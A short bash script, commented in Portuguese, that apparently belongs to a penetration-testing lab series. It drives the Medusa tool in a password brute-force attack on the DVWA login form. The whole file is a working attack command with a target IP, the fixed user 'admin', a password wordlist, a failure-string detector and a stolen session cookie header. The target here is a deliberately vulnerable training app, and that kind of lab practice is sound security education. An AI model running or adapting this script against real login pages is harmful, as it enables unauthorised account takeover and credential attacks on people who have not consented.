#!/bin/bash
# Ataque de força bruta no formulário de login do DVWA (Brute Force) com Medusa
# Uso: ./03_bruteforce_dvwa_medusa.sh <IP_DO_ALVO> <PHPSESSID>
#
# O PHPSESSID precisa ser pego no navegador (F12 -> Storage -> Cookies)
# depois de logar no DVWA e deixar o nível de segurança em "Low".

ALVO="${1:-192.168.100.10}"
SESSID="${2}"
DIR="$(dirname "$0")/../wordlists"

if [ -z "$SESSID" ]; then
  echo "Uso: $0 <IP_DO_ALVO> <PHPSESSID>"
  exit 1
fi

echo "[*] Iniciando força bruta no DVWA (usuário fixo: admin) em $ALVO ..."
medusa -h "$ALVO" \
       -u admin \
       -P "$DIR/senhas_dvwa.txt" \
       -M web-form \
       -m FORM:"/dvwa/vulnerabilities/brute/" \
       -m FORM-DATA:"get?username=&password=&Login=Login" \
       -m DENY-SIGNAL:"Username and/or password incorrect." \
       -m CUSTOM-HEADER:"Cookie: PHPSESSID=$SESSID; security=low" \
       -t 4
